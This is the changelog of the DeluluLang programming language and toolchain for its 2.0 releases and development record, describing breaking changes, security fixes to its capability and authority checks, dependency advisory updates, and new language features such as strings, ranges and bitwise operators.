# Changelog

All notable changes to DeluluLang are recorded here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versions follow the **semver-authority
law** (Constitution invariant 10): *any* widening of what a package can do to your system requires a
major bump, even when the API is unchanged.

Every entry names the ruling that authorized it. Rulings live in
`docs/design/STAGE10_BUILD_ORDER.md` (`D<n>`) and, for Stage 9, `STAGE9_BUILD_ORDER.md` (`S9-D<n>`).
Campaign findings (`C<n>`) live in `docs/design/HARDENING_CAMPAIGN.md`.



## [2.0.1] — 2026-12-22

The first release to download. 2.0.0 was published the same day and withdrawn (D-V2-261). This is 2.0.0 with its two packaging limits and its
security alerts fixed. No program that 2.0.0 accepts is refused, but for the morph aliases named below.

### Fixed

- **The Linux archives start on glibc 2.28 or newer** (Debian 10, Ubuntu 20.04, RHEL 8). 2.0.0's needed 2.39. The build fails if that rises, and
  the install gate also runs on the oldest one.
- **The macOS archive carries its package examples as folders again** (PKG-EXAMPLES-1). In 2.0.0's, `examples/greeter`, `line_driver` and
  `plugin_shout` were poured into one another. The install gate now runs one of them.

### Security

- **On Windows, the broker's client checks whose pipe it opened** before it sends a byte (PIPE-SERVER-1). While no daemon ran, another account of
  the machine could answer under its name and be sent a lease's token.
- **A sensor's read ends with the lease or the grant behind it** (SENSE-HELD-1). A revocation did not reach it.
- **A permit covers a new grant's guarded effects, or does not cover the grant** (MINT-EFFECT-1). One for a file was enough.
- **`--signoff` is held to the run report's rules**: refused before the run where the program could write it or nobody can, never written
  through a link, and exit 1 when it is lost, since the program ran.
- **A thread that panics with a device lock held does not stop the dead-man** (DEADMAN-POISON-1). No way to make one panic is known.
- **A morph's alias may not be a Latin word spelled with another alphabet's letters**, or hold a character that shows as nothing (DL1712).
- **`pyo3` 0.29**, in a build from source: RUSTSEC-2026-0176 and 0177, which were ignored as unreachable. No advisory is ignored now.
  The archives carry no Python. `tokio`, `rustix`, `quinn-proto` and `quinn-udp` are updated for five more; no call to what they name was found.
- The VS Code extension is packaged with `vsce` 4, and `npm audit` finds nothing.
- **How a release is built:** every action and image is pinned to a commit or a digest, pip checks hashes, a release uses no shared cache, each
  workflow starts with read-only rights, and CodeQL and Dependabot are configured.

## [2.0.0] — 2026-12-22 — withdrawn, use 2.0.1

**Breaking** (D-V2-149) — each can stop a 1.x program, driver or deployment: a hardware driver must print `READY` before
its first command (RW 4.19); an ordinary `run` is held to 1 GiB of memory and five minutes of processor time unless
`--limits` sets others; a secret's name can no longer hold `@`; a compiled program or a Contained plugin may no longer use
the WebAssembly 3.0 features the engine enabled by default; on Windows a foreign library no longer falls back to the
application's or the system's directories; the broker daemon's wire refuses bytes after a frame's value; `run FILE.dwx`
refuses the `run` flags it does not apply instead of ignoring them (RW 3.19; since 2026-10-21 it applies `--lease`,
`--broker` and the trace flags); a `.dwx` is refused at the first effect its manifest does not declare (DL1202, RW 4.73);
a `match` that leaves a case uncovered below its top level, or literal arms with no catch-all, is refused (DL0407,
D-V2-172); `deploy plan` refuses a service whose paths, hosts or secrets the environment profile does not name (DL1909,
D-V2-176); `delulu check` refuses a type it infers that is too large to write out, over 100,000 parts (DL0211, D-V2-179);
`authority --within` and `deploy plan` refuse a boundary under which a secret's send, a request's path or a file use's path
is refused when the program runs (D-V2-180, D-V2-181, D-V2-185); a generic's own type and row parameters are rigid in its
body (DL0401, D-V2-184); a top-level constant's value is checked and must be pure (RW 4.82); `run` on every engine, `run
--sandbox`, `build --target wasm`, `test`, `deploy plan`, `publish` and `add` refuse a package whose dependency breaks its
authority pin or carries none, as `build` does (DL1001, D-V2-186); `run --sandbox` refuses a `--report-out` inside a scope
the program may write, as the ordinary run does (D-V2-21, RW 4.84); `r.int(lo, hi)` with `hi <= lo` faults with DL0908
instead of DL0904 (D-V2-190); every `--seed` draws a different sequence than under 1.x, since the seed is mixed first
(D-V2-191), and an actor's draws now follow `--seed` too (D-V2-192); a program that reads `IoErr::Other`'s text
receives the kind of failure, such as `invalid filename`, not the operating system's message (D-V2-193); a `module`
header or an `import` with a keyword in its name is refused as DL0201 at the keyword, where 1.x said DL0209 at the `.`
or refused the next line's item (RW 6.42); a source file that is not UTF-8 is DL0101 at its first bad byte, exit 1, where
1.x made it a usage error, exit 2 (RW 6.43); under `--broker daemon`, a call the program's own capability refuses is
DL0904 before its custody is asked, where 1.x let a Guard rule (DL1410–DL1413) or a revoked or expired lease (DL0801,
DL1402, DL1403) answer it first (RW 4.79, D-V2-195); `run --engine` takes `interp` or `wasm` and refuses any other
value, exit 2, where 1.x ran the interpreter (RW 6.48); a flag value that cannot be read is refused, exit 2, with
nothing run, where 1.x ran on the default. That covers `run --seed abc`, `--clock bogus`, an unreadable `--epoch-ms`,
`--actors-threads` or `--foreign-max-ret`, `test --seed abc`, `test --seed` with no value, and `atlas --budget abc`. The
same goes for an option `atlas`'s query verbs do not know or are given with no value (RW 6.49); in a `match`, a lowercase name
spelled like a constructor of the matched type is refused, DL0302, where 1.x bound it to every value and left the
later arms dead (RW 2.26, D-V2-203); the index in `xs[e] = v` is checked as one that is read, so an index that performs
an effect its function's row does not declare (DL0501), names an unknown name (DL0301), is not an `Int` (DL0401), uses
a binding a `consume` there ended (DL1602), or indexes a value that is no list (DL0405) is refused, where 1.x checked
it. Each broke a rule 1.x's reference already stated (INDEX-TARGET-1, D-V2-205); **a run whose `main` returns `Err`
exits 1 as DL0909, where 1.x said nothing and exited 0** (D-V2-241); a `return`, `?` or `break` inside a lambda is held to
the lambda (DL0401, DL0409, DL0412) and every `return` to its result's capability (DL1603), where 1.x let an effect, a
wrong type or a `ref` out (D-V2-244); a constant holds no function that touches authority or keeps something between calls
(DL0305), and one imported without an evident type writes it (DL0401) (D-V2-245, D-V2-250); a function whose row would hold
two row variables is refused (DL0504), as are a type's name that means two types across modules (DL0302), arithmetic, `len`,
`sort` or a map key on a bare type parameter (DL0401), and a record literal that leaves a field out or gives one twice
(DL0405) (D-V2-246, D-V2-247); a function or a constant may not have a prelude constructor's name, nor a constant any
constructor's, and two packages of a program may not share a module's name (DL0302) (D-V2-247, D-V2-248); a use of a value is
held to the type settled for it later (DL0401, DL0604, DL0605) (D-V2-248); a package's actors are checked, its pins are asked
under any key and of what it re-exports, and its report shows its foreign code and the functions it hands out (DL1001, DL1009)
(D-V2-247, D-V2-249); `Secret.map`'s function may write to nothing outside itself and gives a `Str` (DL0603, DL0401), and its
failure is DL0603; a package's tests read outside the package only by `--test-authority`, and `[package] name` and `version` are
plain words (DL1004) (D-V2-252); a type or an actor of a plugin's own does not cross `get` (`VerifyFailed`); a `delulu.toml` with an unknown
key, or a value of the wrong kind, in a table that says what a package may do is refused (DL1004), and an array on several
lines is read; `rate_hz=0` is refused (D-V2-250); a run stops at an effect its program was not checked to have (DL1101,
D-V2-251); no list of names in a declaration may have one twice, an actor's fields, behaviours and functions being one list
(DL0302, D-V2-254); `recover` of what others hold stays `val`, and a `consume` in a loop's condition is carried (DL1603, DL1602,
D-V2-256); a `target` that is a link out of the package is not built in, nor a file written through a link at a name the
command chose (D-V2-253, D-V2-254); a `net` Guard rule that could match nothing is refused (D-V2-255); a plugin's export that performs an effect its `Grant` does not name is not given (`NotGranted`,
D-V2-258); only a `var` is assigned: assigning a `let`, a
parameter, a `for` loop's variable or a pattern's binding is DL0207, where 1.x allowed it, and `delulu fix` rewrites the
`let` (RW 2.46, D-V2-222); `p.get` refuses a plugin's export at a type narrower than its own, `VerifyFailed`, where 1.x
handed it out (D-V2-210), and a Verified plugin whose tree the parser could not have made is refused, DL1504 (D-V2-234,
D-V2-236); a `.dpx` built by 1.x is rebuilt, its primitive table being version 13; `delulu test` refuses a path or a name
that matches nothing, exit 2, where 1.x passed (D-V2-232); `delulu fix` exits 1 while an error is left (D-V2-232); an
unwritable `--report-out` or `--trace-out` is refused before the program runs (D-V2-227); `keygen`, `sign`, `verify-sig`,
`publish`, `add` and `login` refuse an option they do not document, exit 2 (D-V2-212); and an `edit` whose package would
not check, or whose id names another package, is refused (D-V2-214).

**Known limits of this release.** The everyday language is narrow: no methods on your own types, interfaces, tuples,
sets, JSON or command-line arguments (35 of 53 everyday programs run, `measurements/everyday/`). The interpreter, the
default, is slow on computation: use `--engine wasm`. An internal fault and a closed output pipe both exit 2, the usage
code (`REMAINING_WORK.md` 6.58). A broker that adopts certificates needs `--holder-key` (4.102). The decisions D-V2-227 to
D-V2-258 have had no reader but AI models of one vendor. A `val` can still be written through a `ref`, inside one actor,
through a generic function, a function value or a constructor (2.56). One bit a run is still learned of a secret without
`Declassify`: whether the function given to `Secret.map` failed, and how long it took. The name "DeluluLang" has had no professional
clearance (7.33). `docs/REMAINING_WORK.md` has every open item.

**History.** 2.0.0 is the first release from the public repository, `jessesuniljs1-collab/DeluluLang`, whose history
starts here. Commit hashes and CI run ids cited below, and in every record, refer to the development repository,
`jessesuniljs1-collab/delululang-test` (D-V2-153, D-V2-243).

The sections below are V2's development record, newest first, exactly as each was written when its change landed.

### what fifteen readings found: effects, secrets and pins that no report showed, 2026-12-22

- **Security: a function's effect could escape its type** (LAMBDA-RET-1, D-V2-244). A `return` inside a lambda was checked
  against the enclosing function's result type, so a lambda could hand back a `! {Write}` function as a pure one, and a
  program `delulu authority` called *provably pure* could write, read or use the network under the grants of its run. A
  value of a wrong type could leave the same way. `return`, `?`, `break` and `continue` inside a lambda are the lambda's.
  **Every earlier version is affected; the run's grants, the Guard and the sandbox still bounded what such a program did.**
- **Security: a constant's type and authority were not checked where it was used** (D-V2-245). A constant used by an earlier
  one, or imported from another module, passed for any type; and what a function held by a constant minted, a secret or a
  file capability, was missing from `delulu authority`. A constant has one type everywhere, and a function it holds may
  touch no authority (DL0305): write it as a `fn`.
- **Fixed: `return` and `?` in a lambda or a generic function on `--engine wasm`** left the function around it, and the
  program printed another answer than on the interpreter (INLINE-RET-1).
- **Fixed: a `ref` was given out as `val`** by a `return` inside an `if`, a `match` or a loop, by a lambda's result, and by
  an `if` or `match` whose arms differ (RET-RCAP-1); each is DL1603. Two shapes are still open (RW 2.56).
- **Fixed: constants may be written in any order** (CONST-ORDER-1). One that named a later one stopped with DL0907.
- **Security: a secret's text could leave `Secret.map` without `Declassify`** (SECRET-KEEP-1, SECRET-SAY-1, D-V2-250). Its
  function could copy the plaintext into a list or a variable outside it, and a failing assertion in it printed the
  plaintext. It works on copies now, and its failure says nothing.
- **Security: a package could run a program nobody had checked** (FLAT-TEXT-1, D-V2-249). `run`, `test` and `build --target
  wasm` joined a package's modules by dropping lines that looked like a header, inside comments too, so a comment could make
  another `main` the one that ran. The joined program is compared with the checked one, and a difference does not run.
- **Security: a run performs no effect its report did not show** (ROW-GATE-1, D-V2-251). Each effect is looked up in `main`'s
  checked row before it happens, on both engines, in actors, plugins, tests and the sandbox. One that is not there stops the
  run with DL1101: a hole in the checker is a refused run now, not an effect nobody was told of.
- **Security: a dependency could pass its pin and its ceiling** under another key, by a re-export, by handing out a function,
  or by a module of the application's name (D-V2-247, D-V2-249). A misspelled key in a pin allowed what it meant to limit.
- **Security: `delulu authority` left things out**: a package's foreign code, an actor's Python and compute devices, a
  capability inside a record, and more ways an effect passed for none, through a row's second variable, a type's name in two
  modules, and a constructor's name (D-V2-246 to D-V2-248).
- **Security: a plugin's record was taken for the program's** by its place in a table, and a function it handed out outlived
  its `unload` (PLUGIN-TYPE-1, PLUGIN-GIVES-FN-1, D-V2-250).
- **Security: a program could write its own authority report** (FORGED-REPORT-1, PASTE-1, D-V2-252). A scope in its source is
  printed there, and one with a cursor movement erased the report and wrote another; in `authority --grants`, a list to paste,
  one was a command to the shell. Both are escaped or quoted, and what cannot be is not offered.
- **Security: a downloaded package's tests could read any file into the log** (TEST-READ-1, D-V2-252, D-V2-253).
- **Security: a compiled artifact, a lock file and a plugin could write their own report** the same way (D-V2-253). No command
  of `delulu` lets a string move the cursor of a terminal now (SAY-1); to a file or a pipe the bytes are exact.
- **Security: an actor with two behaviours of one name was reported by the one that did not run** (DUP-NAME-1, D-V2-254), so a
  secret and a capability were in no report.
- **Security: a redirect reached a host the operator had sealed** (REDIRECT-GUARD-1, D-V2-255), and a Guard rule for
  `*.example.com` was shown as active and matched nothing. The Guard is asked of every host a request goes to.
- **Security: `net.special=HOST/path` opened the whole host** where `net` did (SPECIAL-PATH-1, D-V2-256).
- **Security: a revoked or ended lease did not stop Python, a bound C library, a compute dispatch or `readline`**
  (LEASE-FOREIGN-1, D-V2-257). Each asks, at the next call, that the run's node is live and, under a lease, that it holds the effect.
- **Security: a plugin loaded with `effects: []` could perform effects** (PLUGIN-EFFECTS-1, D-V2-258), though the report said it was
  granted none. `p.get` gives an export only within the plugin's grant (`NotGranted`). *Breaking* for a program that relied on it.
- **Security: `--isolation process` could load a library from the project's folder** in place of the system's of that name
  (WORKER-LIB-1, D-V2-254). On Windows the working folder is out of the library search altogether (D-V2-255).
- **Security: a sandbox's host performs no effect outside the program's row**, though the guest be taken over (D-V2-255).
- **Security: a break-glass ticket does not open for a program in a skin**, whose meaning is in another file (D-V2-253).
- **Fixed: an `if` without an `else` is `()`**; the interpreter handed on its block's value (D-V2-253).
- **Fixed: a plugin's export can be given to `map`, `filter`, `find`, `fold`, `and_then` and `map_err`** (D-V2-253).
- **Changed: `audit tail` and `audit query` say the operation, the method and the reason of a refusal** (D-V2-256).
- **Changed: `authority` says which scopes the source asks for beyond the manifest's.**
- **Fixed: every command reads one manifest** (MANIFEST-READ-1). `run`, `test` and `authority` read `delulu.toml` line by
  line: a comment widened `[test-authority]`, and an array on several lines was empty.
- **Fixed: actors work in a package**, and their bodies are checked (PKG-ACTORS-1). Two modules may each have a constructor
  of one name. A module imported by two ways is one module.
- **Fixed: a test runs its own body.** Of two with one name the last ran twice, a dependency's in place of the package's.
- **Fixed: `publish --dry-run` called a package that does not check publishable**; `add` writes under `[dependencies]`.
- **Fixed: the WASM engine** took a `match` arm written after `_`, and read an older variable where a name is bound to a
  `Unit` or a function (D-V2-248). The interpreter ran `fold`'s function argument before its start.

### a `main` that returns `Err` fails its run: DL0909, exit 1, 2026-12-22

- **Breaking: a run whose `main` returns `Err` exits 1, and says why** (D-V2-241). It printed nothing and exited 0, so a
  script, a CI job or an agent read a failed job as done. Now `error[DL0909]: `main` returned `Err`: NotFound`, on the
  interpreter, with `--engine wasm`, for a built `.dwx` and under `--sandbox`; the `--json` envelope and the run report
  carry the diagnostic, and a `--signoff` is withheld. What the program did before it returned stands. An error whose type
  can hold a secret or a capability is reported without its contents. A program that relied on exit 0 returns `Ok`.
- A `main` whose result type is an alias is refused by the WASM engine in words (DL1201). It was left out of the module,
  and `delulu build --target wasm` wrote a `.dwx` that could never run.

### `Option` and `Result` have methods, 2026-12-22

- **`Option`**: `is_some`, `is_none`, `unwrap_or(default)`, `map(f)`, `and_then(f)`, `ok_or(err)`. **`Result`**: `is_ok`,
  `is_err`, `unwrap_or(default)`, `ok()`, `err()`, `map(f)`, `map_err(f)`, `and_then(f)` (RW 2.50, D-V2-240). All total and
  pure, the same on both engines: nothing faults on `None` or `Err`, so there is no `unwrap`, and writing one says what to
  write instead. A function handed to one brings its effects into the caller's row.
- A lambda that writes its result type and ends in a bare `Ok(…)`, `None`, `[]` or `Map()` compiles on the WASM engine.

### ed25519-dalek 3, serde_json 1.0.157 and wasmtime 48.0.12, for 22 advisories, 2026-12-21

- **Security: `curve25519-dalek` 4.1.3 → 5.1.0, through `ed25519-dalek` 2.2.0 → 3.0.0** (RUSTSEC-2026-0620: on the
  AVX-512 backend, a scalar multiplication with an attacker-chosen point can be computed wrongly; every 4.x is in range
  and `ed25519-dalek` 2 cannot take 5.x). Release builds were not on that backend: `curve25519-dalek` 4.1.3 selects it
  only when compiled with a nightly compiler, and DeluluLang is built with the pinned stable 1.96.1. No source change:
  the signing API the project uses is the same in version 3. **Every signature stays byte-identical:** a new test,
  `crates/delulu-runtime/tests/ed25519_kat.rs`, checks the RFC 8032 Ed25519 vectors through the project's own
  `sign_detached`, `verify_detached` and `public_key_hex`, on version 2 before the upgrade and on version 3 after.
- **Security: `serde_json` 1.0.150 → 1.0.157** (RUSTSEC-2026-0649, -0650, -0659) and **`wasmtime` 48.0.9 → 48.0.12**,
  with Cranelift 0.135.9 → 0.135.12 and Pulley 48.0.9 → 48.0.12 (RUSTSEC-2026-0633 to -0643, -0646 to -0648 and
  -0691 to -0693): patch releases, `delulu-wasm`'s Wasmtime feature selection unchanged. **`pin-project-lite` 0.2.17 →
  0.2.19**: 0.2.17 was yanked.
- `cargo deny check` (advisories, bans, licenses, sources) is clean on the updated lockfile.

### unsupported trademark statements removed; `NOTICE` is attribution only, 2026-11-27

- **Licensing (D-V2-239, the owner's word).** "DeluluLang" is not a registered trademark, and no application has been
  filed. The project files no longer make trademark statements that are not established.
  - `TRADEMARK.md` is removed; git history keeps it.
  - `NOTICE` keeps the copyright line and names Jesse Sunil as DeluluLang's original creator. It no longer calls the
    name a trademark, sets a naming rule for derivatives, or says the attribution may never change. Apache-2.0 §4(d)
    makes `NOTICE` informational: it does not modify the licence.
  - `README.md`, `GOVERNANCE.md` and `Cargo.toml` no longer call the name a trademark. `GOVERNANCE.md` says the owner
    holds the copyright in his own work and each contributor keeps the rights in theirs. The packaged archive no
    longer carries `TRADEMARK.md`.
  - **Unchanged:** the code's licence is still Apache-2.0, and `LICENSE` is unchanged. Use, modification,
    redistribution, sale and forking stay as Apache-2.0 allows. Its §6 still grants no permission to use the
    licensor's names or marks beyond describing where the work came from.

### wasmtime 48.0.9 and url 2.5.9, for RUSTSEC-2026-0566 to -0573 and -0592, 2026-11-22

- **Security: wasmtime 48.0.8 → 48.0.9** (with Cranelift 0.135.8 → 0.135.9 and Pulley 48.0.8 → 48.0.9) **and url 2.5.8 →
  2.5.9** (with form_urlencoded 1.2.2 → 1.2.3): 29 packages, patch releases only, nothing added or removed, and
  `delulu-wasm`'s Wasmtime feature selection unchanged. Eight Wasmtime advisories were published on 2026-11-16
  (RUSTSEC-2026-0566 to -0573) and one `url` advisory on 2026-11-20 (RUSTSEC-2026-0592, a stack overflow in
  `Url::origin()` on nested `blob:` URLs). `cargo deny check advisories` clears all nine on the updated lockfile. For
  the build before it, no exposure was identified in the paths reviewed; `docs/DELULULANG_V2/V2_LOG.md` of this date
  lists them, one advisory at a time.

### a certificate is for its holder, 2026-11-17

- **Federation (D-V2-237, FABLE-022).** `delulu broker start --require-anchored-roots <ANCHOR> --holder-key <FILE>`:
  the broker adopts a certificate only if it was issued to the key in that file, which it reads again at every start.
  A certificate issued to another key is refused (DL1415), naming both keys; if the key file is gone or changed, every
  adoption is refused until it is restored. Without `--holder-key` nothing changes: a certificate is a bearer
  credential, as before. `doctor` reports the pin in strict mode.

### a Verified artifact must be a program the parser could have made, 2026-11-17

- **Verified plugins (D-V2-236).** When an artifact is decoded its tree is printed as text and parsed again; it is
  refused (DL1504) unless the text parses and gives the same tree. A reserved word as a name, a `+=` whose value is
  not its own sum, and a literal no source can spell are refused. Decoding a 13 KB program takes
  about 2.3 ms in a release build, where it took 2.1 ms before.
- **`delulu fmt` (FMT-ESCAPE-RAW-1).** A string or f-string that holds a bidirectional control or a line-break
  look-alike by its escape is printed with the escape. Before, the file was refused with DL1702.

### a Verified artifact is held to what the parser guarantees, 2026-11-17

- **A Verified plugin whose tree the compiler could never have built is refused where it is read** (DL1504): two
  nodes under one id, parser placeholders, or a name the lexer does not read as one word (another script, a
  bidirectional control, a space, a dot). Before, such a tree could verify, and one reference-capability rule
  (DL1604) could be skipped that way. An artifact built by `delulu plugin build` is unaffected. (D-V2-234; RW 4.93,
  RW 4.94 in part.)
- **`delulu why <effect> <plugin.dpx>` verifies the artifact before it answers**, and refuses what `plugin verify`
  refuses. It used to answer from stored facts it had not checked. (RW 6.67.)

### a command that did nothing no longer says it passed, 2026-11-17

- **Changed (RW 6.51, D-V2-232): `delulu test` refuses what it was given and cannot find — exit 2, nothing run.** A
  path that does not exist (an argument with a `/` or `\` in it, or ending `.delulu` or `.solulu`) used to be read as
  a filter on test names, match nothing and exit 0 with `0 passed, 0 failed`. So did a filter that matched no test,
  and an option with one dash (`test -v`). Each is now refused in words that name it, before any test runs. A
  package or file with no tests, asked for nothing in particular, is still exit 0. **If a script of yours passes
  `delulu test` a name that matches no test, it now fails where it used to pass.**
- **Changed (RW 6.55, D-V2-232): `delulu fix` exits 1 while the program still has an error.** It exited 0 whatever
  was left. Its `--json` envelope's `diagnostics` and `summary` now describe the program after the repairs (with
  `--dry-run`, the program they would leave), not the one before; `fix.errors_before` and `fix.errors_after` are as
  they were.
- **Fixed (RW 6.79, D-V2-232): `delulu schema validate` counts what it finds.** A document that does not conform
  gets `summary.errors` equal to the number of problems and an `error` object (`kind: "failed"`); it said
  `summary.errors: 0` beside `validate.valid: false`. The exit code was already 1.
- **Fixed (RW 6.78, part): `delulu authority` refuses a `--broker`, `--isolation` or `--foreign-isolation` value that
  `delulu run` refuses**, in the same words, exit 2. It used to print a report labelled with a mode that does not
  exist.
- **Fixed (D-V2-231, amended): on macOS, a command under `--broker daemon` could fail with *"broker unreachable:
  Invalid argument"* after the broker had answered it.** This was in the change of 2026-11-16 only, on the
  development branch, and was found by that change's own CI run before it reached `master`: the client asked for
  its read deadline after sending its request, and macOS refuses that once the broker has closed the connection.
  The deadline is now asked for first.

### a busy broker says so, 2026-11-16

- **Fixed (FABLE-039, RW 4.100, D-V2-231): past 64 requests at once, a command is served instead of being told to
  start a broker that is running.** The daemon reads 64 connections at once. It used to drop the next one unanswered;
  `delulu broker status` then said *"broker not running … start it with `delulu broker start`"* and a run under
  `--broker daemon` failed with DL1401 and the same advice, after whatever it had already done — 101 of 128 runs
  started together succeeded. The daemon now answers such a connection *busy* without reading its request, so
  nothing was decided and nothing recorded, and the command asks again by itself, after a short and partly random
  wait, inside the time it would have waited anyway. 128 of 128 and 256 of 256 now succeed.
- **Changed: three failures that are not a missing broker say what they are.** A broker busy for a command's whole
  wait: *"the broker is running but busy … nothing was done, so ask again"*. A broker that took the connection and
  closed it with no answer: *"whether it acted on the request is not known"*. Only a broker that could not be
  connected to at all is called not running.
- **Wire: `Response::Busy`, additive on `broker/1`.** An older client that meets it reads an answer it does not know
  and fails closed, as it did when the connection was dropped. The daemon's log counts what it turned away, at most
  one line a second.
- **Known limit (RW 4.101):** with the broker saturated — 384 runs started together on one laptop — 20 runs were
  refused by their own dead-man (DL1403). Fail-closed and recorded, but a ceiling.

### the repository map knows the commands, 2026-11-15

- **Added (D-V2-229): `delulu-survey` maps every `delulu` command.** `query verb:run` names the module that handles
  a command and the test suites that drive it; `impact mod:<path> --depth 2` now reaches a module's commands and
  their suites instead of every test in the crate. `docs/survey/SURVEY.md` has a generated *commands* table.
- **Added: an edge says whether it was read or inferred.** `--json` answers (and `delulu mcp`'s `survey_query` and
  `survey_impact`) carry `via.confidence`, `source-derived` or `inferred`; the human rendering prints *(inferred)*
  beside the one kind that is — *a test suite drives a command*. Additive: nothing that was there moved.

### the broker under many clients, 2026-11-15

- **Fixed (FABLE-038, RW 4.99, D-V2-228): a broker whose standard error nobody reads no longer stops.** A foreground
  daemon (`delulu broker start --foreground`) started by a supervisor that keeps its standard error as a pipe and does
  not read it stopped answering every client once the pipe filled — after about 19 lines on Windows — and each client
  then failed closed with DL1401 after 15 s. The daemon now hands its lines to a writer thread and waits at most 50 ms
  for one; when nobody is reading it keeps serving, drops the lines it cannot say, and says how many once it is read
  again. The audit chain was never affected and is still the record. A detached daemon (`broker start`), whose
  standard error is `broker.log`, was not affected.
- **Known (FABLE-039, RW 4.100, open): more than 64 simultaneous requests are shed.** The daemon drops a connection
  past that bound at once, by design; the run that sent it fails with DL1401 — in words that say to start a broker
  that is running — after whatever it had already done. Measured on one Windows laptop: 64 runs at once all succeed;
  at 128 at once 112 did. Keep a fleet of agents under one broker below that until it is fixed.

### the run's own record, 2026-11-14

- **Fixed (RW 6.77, D-V2-227): a report that cannot be written no longer costs a second run.** `run --report-out F`
  and `--trace-out F` are proved writable before the program starts: a path that is a directory, lies in a directory
  that does not exist, or cannot be opened for writing is refused with exit 2, and nothing ran. Before, the program ran
  first, its effects stood, and the command then exited 2 — the code that says the program was never examined.
- **Changed: a report or trace lost after the program ran is exit 1, never 2 or 0.** Standard error says *the program
  ran*, and a program's own failing code is kept. On the sandboxed route a clean run that lost its report used to exit
  0; it exits 1.
- **Fixed (RW 6.83): a refused run's report says why.** A program the checker refuses, a manifest's `DL0701` and
  `--preflight`'s `DL0703` are in the report's `diagnostics`, with `summary` counting them; before, the report said
  `diagnostics: []`. A sandboxed run refused before its guest starts now writes a report (`outcome.ran: false`,
  `sandbox.backend: none`); it wrote none.
- **Hardened:** the sandboxed route writes its report without following a symbolic link at the path's last component,
  as the ordinary route always has (D-V2-21).
- **Words:** a `--report-out` in a directory that does not exist is refused by naming the directory, where it said
  *"a dangling link on the way?"*.

### bitwise operators, 2026-11-12

- **Added (RW 2.35, D-V2-226):** bitwise operators, on both engines.
  - `&`, `|`, `^` and `~` work on an `Int`'s 64 bits in two's complement, and `<<` and `>>` move them; each binary one
    has its compound form (`flags |= 1 << 3`, `m &= ~mask`, `x >>= 2`).
  - An `Int` literal may be written in octal (`0o755`) and binary (`0b1010`) as well as hexadecimal, any of them grouped
    by `_` (`0b1111_0000`).
  - Precedence is Python's and Rust's: looser than arithmetic, tighter than a comparison, `&` before `^` before `|` — so
    `x & 1 == 0` asks whether `x` is even. `>>` copies the sign in (`-8 >> 1` is `-4`); `<<` drops the bits it moves past
    the 64th (`1 << 63` is the smallest `Int`).
  - A shift count outside 0 to 63 stops the program with DL0908, the same words on both engines — never a count quietly
    taken modulo 64, as the hardware takes it.
- **Refusals that name what was meant**, each once: `&`, `|` or `^` on two `Bool`s (naming `&&`, `||`, `!=`), a
  `Float` under a bitwise operator (naming `int(x)`), `!` on an `Int` (naming `~`), `~` on a `Bool` (naming `!`), a
  line beginning with `|` (*end the line above with the operator*), a digit a base lacks (`0b102`), and a literal past
  `Int`'s largest in any base (naming `1 << 63` and `~`).
- **`delulu fmt`** keeps an `Int` literal as written — its base, digits and grouping, the base's letter lowered — where
  it printed the value in decimal (`0xFF00` became `65280`); and it parenthesizes a bitwise or shift operator that
  stands beside a different binary operator (`(x & 1) == 0`, `(a & b) | c`, `1 << (n - 1)`), because C, Java and
  JavaScript bind `&` below `==` and a reader from them would read the other grouping.

### strings, 2026-11-10

- **Added (RW 2.37, D-V2-225):** strings, on both engines.
  - `f"hello {name}, {n + 1} items"` is an f-string: each `{…}` hole is any expression, turned into text as `str(…)`
    turns it (a secret, a capability or `Root` in a hole is DL0604, as in `str`), and `{{`/`}}` write a brace. A plain
    string is never interpolated, so every existing program means the same. An effect or a capability used in a hole is
    in its function's row and in `delulu authority` like any other call. `delulu fmt` keeps an f-string as written.
  - `s[i]` is the `i`th character, a one-character `Str` (DL0903 past either end).
  - `Str`: `find` and `rfind` (`Option[Int]`), `count`, `ends_with`, `repeat(n)`, `pad_left(width, fill)`,
    `pad_right(width, fill)`, `trim_start`, `trim_end` and `is_empty` — every position a character's, not a byte's.
  - `Float.to_fixed(digits)`: `3.14159.to_fixed(2)` is `"3.14"`, rounded as Python's `f"{x:.2f}"`.
  - On `--engine wasm`, a `match` on a `Str`, an `Int` or a `Bool` with literal arms compiles (it was DL1201).
- **Changed — an answer moves (`STABILITY.md` §1):** `str` of a `Float` of magnitude 1e16 or more, or below 1e-4 (not
  zero), prints with an exponent, as its literal is spelled: `str(100.0.exp())` is `2.6881171418161356e43` (it printed
  all 44 digits), `str(1.0e-6)` is `1.0e-6` (it was `0.000001`). Every other `Float` prints as before, and every printed
  `Float` reads back as the same number.
- **Refusals that say how it is written:** Python's `{x:.2f}`, `{x!r}` and `{x=}` in a hole are DL0201 naming
  `{x.to_fixed(2)}` and `{s.pad_left(8, " ")}`; `{}` is DL0202; a lone `}` in an f-string is DL0101; `s[i] = …` is
  DL0405, once (a string does not change in place). RW 2.48: `1e300` is DL0104 *"a Float literal needs a fraction
  before its exponent: write `1.0e300`"*, once — it was DL0201 about a missing `)` and DL0301 about a name `e300`.
- A `repeat` or a pad that would build more than 2^28 bytes is DL0908 before anything is allocated; `to_fixed` takes 0
  to 100 digits (DL0908 past that); a pad's fill is one character (DL0908 otherwise).

### ranges, 2026-11-10

- **Added (RW 2.36, D-V2-224):** ranges, on both engines.
  - `lo..hi` is the `Int`s from `lo` up to but not including `hi`, and `lo..=hi` up to and including `hi`: the
    prelude's `range(lo, hi)` written as operators, each a `List[Int]`. A range binds looser than arithmetic and tighter
    than comparison (`0..n + 1`, `xs == 0..3`) and does not chain.
  - A `for` over a range counts without building a list, so `for i in 0..1000000000000` runs and `1..=n` reaches
    `Int`'s largest value. `for _ in 0..n` repeats a body.
  - `List.step_by(k)`: every `k`th element from the first (`(0..10).step_by(3)` is `[0, 3, 6, 9]`).
  - On `--engine wasm`, `range(lo, hi)` (it was DL1201), the free `len(x)` and `push(xs, v)`, and `Cap[Console].print`
    (it was DL1201) now compile.
- **Changed — refused where it ran (`STABILITY.md` §1):** every free builtin reads its arguments. `str(1, 2)`,
  `Some()`, `Ok(1, 2)`, `range(1)` and `range(0, 3, 9)` are DL0403; `range(1.5, "x")`, `len(5)`, `parse_int(5)` and
  `push(5, 3)` are DL0401. Each checked clean before and printed a wrong or meaningless answer. A `Float` bound's
  refusal says how to step by a fraction, and a third `range` argument's names `step_by`. `a..b..c` is DL0201 and
  `...` is DL0101, each naming both spellings.
- **Fixed:** `range(0, 1000000000000)` aborted the interpreter (`memory allocation … failed`, SIGABRT) and
  `range(-9223372036854775807, 9223372036854775807)` panicked (`capacity overflow`). A range used as a list holds at
  most 268,435,456 values; a longer one is DL0908, in the same words on both engines. `len(m)` of a `Map` was 0; it
